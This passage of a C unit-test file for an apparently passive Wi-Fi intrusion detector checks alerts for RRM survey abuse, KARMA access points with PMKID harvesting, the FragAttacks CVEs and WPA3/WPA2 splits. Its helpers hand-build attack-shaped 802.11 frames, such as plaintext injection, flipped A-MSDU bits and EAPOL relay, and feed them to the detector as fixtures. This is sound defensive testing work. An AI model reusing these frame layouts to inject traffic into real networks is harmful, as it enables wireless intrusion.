    alerts_clear(); ownership_clear(); rrm_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x80, "guest-net", "WPA2", RSN_AKM_PSK, 2, 300);
    feed_rrm(RRM_AP, RRM_CLI, RRM_SURVEY_THRESH, "corp-wifi");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RRM_SURVEY_ABUSE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "never beaconed that SSID") != NULL);
    ASSERT_EQ(strcmp(s.alerts[idx].technique, "T1595.002"), 0);
    rrm_clear();
}

static void test_rrm_unheard_asker_does_not_fire(void) {
    /* The hop-mode guard. A BSSID we have never heard beacon tells us
     * nothing about what it does or does not advertise — inferring
     * "never beaconed that SSID" from a sampling gap would make --hop
     * fire on every AP the sweep happened to miss. */
    alerts_clear(); ownership_clear(); rrm_clear();
    sloth_state_t s; seed_state(&s);
    feed_rrm(RRM_AP, RRM_CLI, RRM_SURVEY_THRESH * 2, "corp-wifi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RRM_SURVEY_ABUSE), -1);
    rrm_clear();
}

static void test_rrm_multi_vap_ssid_history_exonerates(void) {
    /* One radio, several VAPs: the SSID may be in the AP's history
     * rather than its current beacon. Matching only the live SSID would
     * report every multi-SSID deployment as fishing. */
    alerts_clear(); ownership_clear(); rrm_clear();
    sloth_state_t s; seed_state(&s);
    beacon_ap_t *a = add_ap(&s, 0x80, "guest-net", "WPA2", RSN_AKM_PSK, 2, 300);
    snprintf(a->ssid_history[0], 33, "corp-wifi");
    a->ssid_history_n = 1;
    feed_rrm(RRM_AP, RRM_CLI, RRM_SURVEY_THRESH * 2, "corp-wifi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RRM_SURVEY_ABUSE), -1);
    rrm_clear();
}

static void test_rrm_outsider_surveying_my_ssid_is_crit(void) {
    /* The strongest condition: someone else's AP asking the operator's
     * clients about the operator's network. */
    alerts_clear(); ownership_clear(); rrm_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x80, "guest-net", "WPA2", RSN_AKM_PSK, 2, 300);
    ownership_add_ssid("corp-wifi");
    feed_rrm(RRM_AP, RRM_CLI, RRM_SURVEY_THRESH, "corp-wifi");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RRM_SURVEY_ABUSE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "surveying YOUR network") != NULL);
    ownership_clear(); rrm_clear();
}

static void test_rrm_my_own_ap_surveying_my_ssid_is_not_an_outsider(void) {
    /* Designating both the SSID and the BSSID means this is the
     * operator's own controller doing its job. */
    alerts_clear(); ownership_clear(); rrm_clear();
    sloth_state_t s; seed_state(&s);
    add_ap(&s, 0x80, "guest-net", "WPA2", RSN_AKM_PSK, 2, 300);
    ownership_add_ssid("corp-wifi");
    ownership_add_bssid("aa:bb:cc:dd:ee:80");
    feed_rrm(RRM_AP, RRM_CLI, RRM_SURVEY_THRESH, "corp-wifi");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RRM_SURVEY_ABUSE);
    /* Still fires — the asker has never beaconed that SSID — but as a
     * WARN, not as an outsider surveying the network. */
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "surveying YOUR network") == NULL);
    ownership_clear(); rrm_clear();
}


/* ── KARMA tool hint + PMKID harvest (#68) ───────────────── */

static void test_karma_pmkid_harvest_noted(void) {
    /* Unlike a tool's beacon quirks, a harvested PMKID is a *protocol*
     * observable — an AP soliciting them is doing something
     * hcxdumptool-shaped whichever binary is doing it. So this half of
     * #68 needs no signature table and works today. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    beacon_ap_t *a = add_ap(&s, 0x90, "free-wifi", "OPEN", 0, 0, 300);
    for (int i = 0; i < KARMA_SSID_THRESH; i++)
        snprintf(a->ssid_history[a->ssid_history_n++], 33, "net-%d", i);

    eapol_event_t *e = &s.eapol_events[s.eapol_count++];
    memset(e, 0, sizeof(*e));
    memcpy(e->bssid, a->bssid, 6);
    e->has_pmkid = 1;

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "+PMKID") != NULL);
    /* Noted, never escalated (#90). A PMKID from this BSSID is what a
     * legitimate 802.11r / PMK-caching exchange produces too, and a
     * passive sensor corroborates but never confirms (#145 ruling 2),
     * so a candidate whose only evidence beyond the SSID count is a
     * PMKID stays WARN. The fixture has no PNL client, no deauth flood
     * and no tool match, so nothing else could hold it at WARN or lift
     * it to CRIT. Seen to fail with `|| pmkid` added to rule_karma_ap()'s
     * CRIT condition in src/alerts/rules_twin.c. */
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_karma_pmkid_from_another_bssid_not_credited(void) {
    /* A PMKID harvested elsewhere says nothing about this AP. Matching
     * on presence rather than on the BSSID would credit every KARMA AP
     * in range with someone else's evidence. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    beacon_ap_t *a = add_ap(&s, 0x91, "free-wifi", "OPEN", 0, 0, 300);
    for (int i = 0; i < KARMA_SSID_THRESH; i++)
        snprintf(a->ssid_history[a->ssid_history_n++], 33, "net-%d", i);

    eapol_event_t *e = &s.eapol_events[s.eapol_count++];
    memset(e, 0, sizeof(*e));
    e->bssid[5] = 0xff;                  /* a different AP */
    e->has_pmkid = 1;

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "+PMKID") == NULL);
}

static void test_karma_names_no_tool_while_the_table_is_empty(void) {
    /* The mechanism is wired; the data is honest about not existing.
     * Until a real signature lands the alert must not speculate — and
     * when one does, this test is what proves the wiring already
     * worked. */
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    beacon_ap_t *a = add_ap(&s, 0x92, "free-wifi", "OPEN", 0, 0, 300);
    a->beacon_ms = 100;
    a->fp.vendor_ies_hash = 0xdeadbeef;
    for (int i = 0; i < KARMA_SSID_THRESH; i++)
        snprintf(a->ssid_history[a->ssid_history_n++], 33, "net-%d", i);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "[") == NULL);
}

/* ── FragAttacks (#75 slice 1) ───────────────────────────── */

/* The detector module is fed frames, not state fields, so these seed it
 * the way the capture path does. Downlink (FromDS) frame: addr1 = DA,
 * addr2 = BSSID, addr3 = SA. */
static int frag_frame(uint8_t *f, uint8_t fc1, const uint8_t *da,
                      const uint8_t *bssid, const uint8_t *sa,
                      int frag_num, uint16_t ethertype) {
    memset(f, 0, 128);
    f[0] = 2 << 2;
    f[1] = (uint8_t)(fc1 | 0x02);            /* FromDS */
    memcpy(f + 4, da, 6); memcpy(f + 10, bssid, 6); memcpy(f + 16, sa, 6);
    f[22] = (uint8_t)(frag_num & 0x0f);
    if (fc1 & 0x40) return 40;               /* protected: body is ciphertext */
    f[24] = 0xaa; f[25] = 0xaa; f[26] = 0x03;
    f[30] = (uint8_t)(ethertype >> 8);
    f[31] = (uint8_t)(ethertype & 0xff);
    return 36;
}

static const uint8_t FA_BSS[6] = { 0x02, 0xaa, 0xbb, 0, 0, 1 };
static const uint8_t FA_STA[6] = { 0x02, 0xaa, 0xbb, 0, 0, 0x10 };
static const uint8_t FA_AP[6]  = { 0x02, 0xaa, 0xbb, 0, 0, 0x20 };
static const uint8_t FA_BC[6]  = { 0xff, 0xff, 0xff, 0xff, 0xff, 0xff };

static void test_frag_plaintext_fires(void) {
    alerts_clear();
    frag_clear();
    uint8_t f[128];
    int n = frag_frame(f, 0x40, FA_STA, FA_BSS, FA_AP, 0, 0);  /* key install */
    frag_observe(f, n, 1000);
    n = frag_frame(f, 0, FA_STA, FA_BSS, FA_AP, 0, 0x0800);
    frag_observe(f, n, 1001);

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_FRAG_PLAINTEXT);
    ASSERT(i >= 0);
    if (i >= 0) {
        /* A station whose encrypted traffic we have already seen has no
         * legitimate reason to send one plaintext non-EAPOL frame, so
         * this is CRIT on the first, not on a threshold. */
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "CVE-2020-26140") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "02:aa:bb:00:00:01") != NULL);
    }
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_BCAST), -1);
    frag_clear();
}

static void test_frag_bcast_fires(void) {
    alerts_clear();
    frag_clear();
    uint8_t f[128];
    int n = frag_frame(f, 0x40, FA_STA, FA_BSS, FA_AP, 0, 0);
    frag_observe(f, n, 1000);
    n = frag_frame(f, 0x04, FA_BC, FA_BSS, FA_AP, 0, 0x0800);  /* MoreFrag */
    frag_observe(f, n, 1001);

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_FRAG_BCAST);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "CVE-2020-26145") != NULL);
    }
    /* The two must not both fire on one frame, or the alert names the
     * wrong CVE and sends the operator to the wrong advisory. */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_PLAINTEXT), -1);
    frag_clear();
}

static void test_frag_amsdu_fires(void) {
    /* A protected QoS frame and its replay with the A-MSDU bit flipped.
     * CCMP header layout: PN0 PN1 rsvd KeyID PN2..PN5 at offset 26
     * (24 + 2 QoS), ExtIV bit set in the KeyID octet. */
    alerts_clear();
    frag_clear();
    uint8_t f[128];
    for (int pass = 0; pass < 2; pass++) {
        memset(f, 0, sizeof(f));
        f[0] = (uint8_t)((8 << 4) | (2 << 2));   /* QoS Data */
        f[1] = 0x02 | 0x40;                      /* FromDS + Protected */
        memcpy(f + 4,  FA_STA, 6);
        memcpy(f + 10, FA_BSS, 6);
        memcpy(f + 16, FA_AP,  6);
        f[22] = 0x10;
        f[24] = pass ? 0x80 : 0x00;              /* the flipped bit */
        f[26] = 0x42;                            /* PN0 */
        f[29] = 0x20;                            /* ExtIV */
        frag_observe(f, 50, 1000 + pass);
    }
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_FRAG_AMSDU);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "CVE-2020-24588") != NULL);
    }
    /* Encrypted frames: none of the plaintext rules may fire on them,
     * or the operator gets three CVEs for one event. */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_PLAINTEXT), -1);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_BCAST), -1);
    frag_clear();
}

/* One A-MSDU subframe with a controllable LLC/SNAP EtherType — the
 * signal CVE-2020-26144 needs and frag_frame() above cannot give it,
 * because frag_frame builds a non-QoS frame with no A-MSDU bit at all. */
static int frag_amsdu_frame(uint8_t *f, const uint8_t *da,
                            const uint8_t *bssid, const uint8_t *sa,
                            uint16_t sub_ethertype) {
    memset(f, 0, 128);
    f[0] = (uint8_t)((8 << 4) | (2 << 2));   /* QoS Data */
    f[1] = 0x02;                              /* FromDS */
    memcpy(f + 4,  da,    6);
    memcpy(f + 10, bssid, 6);
    memcpy(f + 16, sa,    6);
    f[24] = 0x80;                             /* QoS Control: A-MSDU=1 */
    int sub_hdr = 26;
    memcpy(f + sub_hdr,     da, 6);           /* subframe DA */
    memcpy(f + sub_hdr + 6, sa, 6);           /* subframe SA */
    int llc = sub_hdr + 14;
    f[llc + 0] = 0xaa; f[llc + 1] = 0xaa; f[llc + 2] = 0x03;
    f[llc + 6] = (uint8_t)(sub_ethertype >> 8);
    f[llc + 7] = (uint8_t)(sub_ethertype & 0xff);
    f[llc + 8] = 0x45;
    return llc + 9;
}

static void test_frag_amsdu_eapol_fires(void) {
    /* A plaintext A-MSDU whose sub-frame claims EAPOL, after the same
     * station's key install was witnessed. Real EAPOL is never
     * aggregated, so this has no benign reading. */
    alerts_clear();
    frag_clear();
    uint8_t f[128];
    int n = frag_frame(f, 0x40, FA_STA, FA_BSS, FA_AP, 0, 0);  /* key install */
    frag_observe(f, n, 1000);
    n = frag_amsdu_frame(f, FA_STA, FA_BSS, FA_AP, 0x888E);
    frag_observe(f, n, 1001);

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_FRAG_AMSDU_EAPOL);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "CVE-2020-26144") != NULL);
    }
    /* Not the plain-unicast rule's territory, or the operator gets sent
     * to the wrong advisory. */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_PLAINTEXT), -1);
    frag_clear();
}

static void test_frag_amsdu_eapol_silent_on_ordinary_aggregation(void) {
    /* A subframe carrying anything other than EAPOL is just a driver
     * aggregating frames, which is routine. */
    alerts_clear();
    frag_clear();
    uint8_t f[128];
    int n = frag_frame(f, 0x40, FA_STA, FA_BSS, FA_AP, 0, 0);
    frag_observe(f, n, 1000);
    n = frag_amsdu_frame(f, FA_STA, FA_BSS, FA_AP, 0x0800);
    frag_observe(f, n, 1001);

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_AMSDU_EAPOL), -1);
    frag_clear();
}

/* CVE-2020-24587 — drives a real M3 through eapol_log.c so the rule
 * reads the same generation counter frag_track() does, not a
 * test-only shortcut. */
static const uint8_t FA_ANONCE[32] = {
    0xa0,0xa1,0xa2,0xa3,0xa4,0xa5,0xa6,0xa7,
    0xa8,0xa9,0xaa,0xab,0xac,0xad,0xae,0xaf,
    0xb0,0xb1,0xb2,0xb3,0xb4,0xb5,0xb6,0xb7,
    0xb8,0xb9,0xba,0xbb,0xbc,0xbd,0xbe,0xbf,
};
static const uint8_t FA_ANONCE2[32] = {
    0x20,0x21,0x22,0x23,0x24,0x25,0x26,0x27,
    0x28,0x29,0x2a,0x2b,0x2c,0x2d,0x2e,0x2f,
    0x30,0x31,0x32,0x33,0x34,0x35,0x36,0x37,
    0x38,0x39,0x3a,0x3b,0x3c,0x3d,0x3e,0x3f,
};

static void frag_drive_m3(const uint8_t *bssid, const uint8_t *sta,
                          const uint8_t *anonce) {
    uint8_t body[99];
    memset(body, 0, sizeof(body));
    body[0] = 0x02; body[1] = 0x03;
    uint16_t ki = (1 << 8) | (1 << 7) | (1 << 6) | (1 << 3) | 0x02;
    body[4] = 0x02;
    body[5] = (uint8_t)(ki >> 8);
    body[6] = (uint8_t)(ki & 0xff);
    memcpy(body + 17, anonce, 32);
    body[2] = 0; body[3] = 99 - 4;

    uint8_t f[160];
    memset(f, 0, sizeof(f));
    f[0] = 0x08; f[1] = 0x02;                  /* Data, FromDS */
    memcpy(f + 4,  sta,   6);
    memcpy(f + 10, bssid, 6);
    memcpy(f + 16, bssid, 6);
    f[24] = 0xaa; f[25] = 0xaa; f[26] = 0x03;
    f[30] = 0x88; f[31] = 0x8E;
    memcpy(f + 32, body, sizeof(body));
    eapol_observe_dot11(f, 32 + (int)sizeof(body), -50, 6, time(NULL), 0);
}

static void test_frag_mixkey_fires(void) {
    alerts_clear();
    frag_clear();
    eapol_clear();
    frag_drive_m3(FA_BSS, FA_AP, FA_ANONCE);
    uint8_t f[128];
    int n = frag_frame(f, 0x44, FA_STA, FA_BSS, FA_AP, 0, 0);  /* Protected+MoreFrag */
    frag_observe(f, n, 1000);
    frag_drive_m3(FA_BSS, FA_AP, FA_ANONCE2);                  /* the rekey */
    n = frag_frame(f, 0x40, FA_STA, FA_BSS, FA_AP, 1, 0);      /* Protected */
    frag_observe(f, n, 1010);

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_FRAG_MIXKEY);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "CVE-2020-24587") != NULL);
    }
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_MIXED), -1);
    frag_clear();
    eapol_clear();
}

static void test_frag_mixkey_silent_without_a_rekey(void) {
    alerts_clear();
    frag_clear();
    eapol_clear();
    frag_drive_m3(FA_BSS, FA_AP, FA_ANONCE);
    uint8_t f[128];
    int n = frag_frame(f, 0x44, FA_STA, FA_BSS, FA_AP, 0, 0);
    frag_observe(f, n, 1000);
    n = frag_frame(f, 0x40, FA_STA, FA_BSS, FA_AP, 1, 0);
    frag_observe(f, n, 1010);

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_MIXKEY), -1);
    frag_clear();
    eapol_clear();
}

static void test_frag_pn_gap_and_eapol_relay_fire(void) {
    /* The last two of the twelve. Neither needs a witnessed key
     * install: the PN is itself proof of protection, and an EAPOL frame
     * between two stations is wrong on its own addressing. */
    alerts_clear();
    frag_clear();
    uint8_t f[128];

    /* Two encrypted fragments whose PNs jump while the fragment number
     * advances by one. */
    for (int pass = 0; pass < 2; pass++) {
        memset(f, 0, sizeof(f));
        f[0] = (uint8_t)((8 << 4) | (2 << 2));
        f[1] = (uint8_t)(0x02 | 0x40 | (pass ? 0 : 0x04));  /* MoreFrag on 0 */
        memcpy(f + 4,  FA_STA, 6);
        memcpy(f + 10, FA_BSS, 6);
        memcpy(f + 16, FA_AP,  6);
        f[22] = (uint8_t)pass;                   /* fragment number */
        f[26] = pass ? 0xF0 : 0x01;              /* PN0 jumps, not +1 */
        f[29] = 0x20;                            /* ExtIV */
        frag_observe(f, 50, 1000);
    }

    /* An EAPOL frame between two stations. */
    memset(f, 0, sizeof(f));
    f[0] = (uint8_t)(2 << 2);
    f[1] = 0x02;                                 /* FromDS */
    memcpy(f + 4,  FA_STA, 6);                   /* DA    */
    memcpy(f + 10, FA_BSS, 6);                   /* BSSID */
    memcpy(f + 16, FA_AP,  6);                   /* SA — not the AP */
    f[24] = 0xaa; f[25] = 0xaa; f[26] = 0x03;
    f[30] = 0x88; f[31] = 0x8e;
    frag_observe(f, 36, 1001);

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_FRAG_PN_GAP);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "CVE-2020-26146") != NULL);
    }
    int j = find_alert(&s, ALERT_TYPE_FRAG_EAPOL_RELAY);
    ASSERT(j >= 0);
    if (j >= 0) {
        ASSERT_EQ(s.alerts[j].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[j].detail, "CVE-2020-26139") != NULL);
    }
    /* EAPOL is exempt from the plaintext rule, so one frame must not
     * produce two CVEs. */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_PLAINTEXT), -1);
    frag_clear();
}

static void test_frag_quiet_on_an_open_network(void) {
    /* Every frame unprotected, none of it an attack. The case that
     * decides whether this detector is usable at all. */
    alerts_clear();
    frag_clear();
    uint8_t f[128];
    for (int k = 0; k < 10; k++) {
        int n = frag_frame(f, 0, FA_STA, FA_BSS, FA_AP, 0, 0x0800);
        frag_observe(f, n, 1000 + k);
        n = frag_frame(f, 0x04, FA_BC, FA_BSS, FA_AP, 0, 0x0800);
        frag_observe(f, n, 1000 + k);
    }
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_PLAINTEXT), -1);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_BCAST), -1);
    frag_clear();
}

/* #180: FRAG_EAPOL_RELAY on an 802.11be AP MLD. The AP's own M1 has its
 * MLD MAC as SA (addr3), the link BSSID as addr2. FA_MLD is FA_LINK's
 * vendor-style sibling (octet 0 gains bits 1 and 5, octet 5 minus one);
 * FA_LINK is the link address. */
static const uint8_t FA_LINK[6] = { 0x00, 0x00, 0x5e, 0x00, 0x53, 0x30 };
static const uint8_t FA_MLD[6]  = { 0x22, 0x00, 0x5e, 0x00, 0x53, 0x2f };

static void test_frag_eapol_relay_quiet_on_an_ap_mld(void) {
    /* With the beacon's MLD on file, and without any beacon (the
     * sibling heuristic). Seen red pass by pass: the beacon-MLD branch
     * answering FRAG_AP_NO fires pass 0, mld_sibling() answering 0
     * fires pass 1, and the pre-#180 BSSID-only test fires both. */
    for (int pass = 0; pass < 2; pass++) {
        alerts_clear();
        frag_clear();
        if (pass == 0) frag_note_beacon(FA_LINK, FA_MLD, 999);
        uint8_t f[128];
        int n = frag_frame(f, 0, FA_STA, FA_LINK, FA_MLD, 0, 0x888E);
        frag_observe(f, n, 1000);
        sloth_state_t s; seed_state(&s);
        alerts_update(&s);
        ASSERT_EQ(find_alert(&s, ALERT_TYPE_FRAG_EAPOL_RELAY), -1);
    }
    frag_clear();
}

static void test_frag_eapol_relay_names_the_sibling_guess(void) {
    /* A real relay on a BSS where the heuristic also withheld a frame:
     * the alert fires, and its detail says a guess was made. Seen red
     * with frag_sibling_note() returning "" unconditionally. */
    alerts_clear();
    frag_clear();
    static const uint8_t ODD[6] = { 0x06, 0x11, 0x22, 0x33, 0x44, 0x55 };
    uint8_t f[128];
    int n = frag_frame(f, 0, FA_STA, FA_LINK, FA_MLD, 0, 0x888E);
    frag_observe(f, n, 1000);
    n = frag_frame(f, 0, FA_STA, FA_LINK, ODD, 0, 0x888E);
    frag_observe(f, n, 1001);
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_FRAG_EAPOL_RELAY);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strstr(s.alerts[i].detail, "1 EAPOL frame forwarded") != NULL);
        ASSERT(strstr(s.alerts[i].detail,
                      "; 1 more withheld as the AP MLD (mld-sibling heuristic)")
               != NULL);
    }
    frag_clear();
}

/* ── SAE/PSK split (#74 Detector B, concurrent half) ─────── */

/* add_beacon() sets no AKM bits, so the split rule needs a variant that
 * does. enc stays the display string it always was; akm_bits is the
 * machine-readable form the rule reads. */
static void add_beacon_akm(sloth_state_t *s, const char *ssid,
                           const uint8_t bssid[6], const char *enc,
                           uint32_t akm_bits) {
    add_beacon(s, ssid, bssid, enc);
    if (s->beacon_count > 0)
        s->beacon_aps[s->beacon_count - 1].akm_bits = akm_bits;
}

static void add_assoc_req_akm(sloth_state_t *s, const uint8_t bssid[6],
                              uint32_t akm_bits) {
    if (s->assoc_req_count >= MAX_ASSOC_ENTRIES) return;
    assoc_req_t *r = &s->assoc_reqs[s->assoc_req_count++];
    memset(r, 0, sizeof(*r));
    memcpy(r->bssid, bssid, 6);
    r->sta[0]   = 0x02; r->sta[5] = 0x99;
    r->akm_bits = akm_bits;
    r->ts       = time(NULL);
}

static void test_sae_psk_split_fires(void) {
    /* The gap between rule_evil_twin's two branches: WPA2 is not weak,
     * so the CRIT branch skips it, and the ciphers differ, so the WARN
     * branch skips it too. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    uint8_t b[6] = { 0xaa, 0xbb, 0xcc, 0, 0, 2 };
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "Corp", b, "WPA2", RSN_AKM_PSK);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT);
    ASSERT(i >= 0);
    if (i >= 0) {
        /* Different vendor OUI removes the one benign explanation — the
         * same physical AP's other radio. */
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "SAE-only on 00:11:22") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "PSK-only on aa:bb:cc") != NULL);
    }
}

static void test_sae_psk_split_same_vendor_is_warn(void) {
    /* A dual-band unit configured inconsistently is a real finding and
     * not an intrusion. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    uint8_t b[6] = { 0x00, 0x11, 0x22, 0, 0, 2 };
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "Corp", b, "WPA2", RSN_AKM_PSK);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_WARN);
}

static void test_sae_psk_split_escalates_when_taken(void) {
    /* Offered-and-taken is the difference between a misconfiguration
     * and an incident, so it outranks the same-vendor discount. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    uint8_t b[6] = { 0x00, 0x11, 0x22, 0, 0, 2 };
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "Corp", b, "WPA2", RSN_AKM_PSK);
    add_assoc_req_akm(&s, b, RSN_AKM_PSK);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "client associated") != NULL);
    }
}

static void test_transition_mode_is_not_a_split(void) {
    /* An AP offering PSK *and* SAE is ALERT_TYPE_WPA_DOWNGRADE (#62).
     * Each side of a split must offer one family and not the other, so
     * a transition-mode AP is neither side. Without this the two rules
     * both fire on every WPA3-transition network in range and the
     * operator gets two names for one fact. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    uint8_t b[6] = { 0xaa, 0xbb, 0xcc, 0, 0, 2 };
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE | RSN_AKM_PSK);
    add_beacon_akm(&s, "Corp", b, "WPA2", RSN_AKM_PSK);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT), -1);

    /* And the mirror: transition mode on the PSK side. */
    alerts_clear();
    seed_state(&s);
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "Corp", b, "WPA2", RSN_AKM_PSK | RSN_AKM_SAE);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT), -1);
}

static void test_sae_psk_split_quiet_cases(void) {
    uint8_t a[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    uint8_t b[6] = { 0xaa, 0xbb, 0xcc, 0, 0, 2 };

    /* Two SAE-only APs under one SSID: a normal WPA3 deployment. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "Corp", b, "WPA3", RSN_AKM_SAE);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT), -1);

    /* Different SSIDs: unrelated networks, one WPA3 and one WPA2, which
     * is what most of the air looks like. */
    alerts_clear();
    seed_state(&s);
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "Guest", b, "WPA2", RSN_AKM_PSK);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT), -1);

    /* Hidden SSID cannot be correlated, so an empty name must not match
     * every other empty name and indict the whole band. */
    alerts_clear();
    seed_state(&s);
    add_beacon_akm(&s, "", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "", b, "WPA2", RSN_AKM_PSK);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT), -1);

    /* OWE beside SAE is the OWE-transition pattern, already covered by
     * WPA_DOWNGRADE. It is neither the PSK nor the SAE side here. */
    alerts_clear();
    seed_state(&s);
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "Corp", b, "OPEN", RSN_AKM_OWE);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT), -1);

    /* And an SSID with only one AP has nothing to disagree with. */
    alerts_clear();
    seed_state(&s);
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT), -1);
}

static void test_sae_psk_split_covers_the_akm_families(void) {
    /* FT-PSK and SAE-EXT-KEY are the same lanes under different suite
     * numbers. A rule matching only suite 2 and suite 8 misses a
     * WPA3-R3 AP entirely — the #62 widening argument, restated here
     * because this rule reads akm_bits directly. */
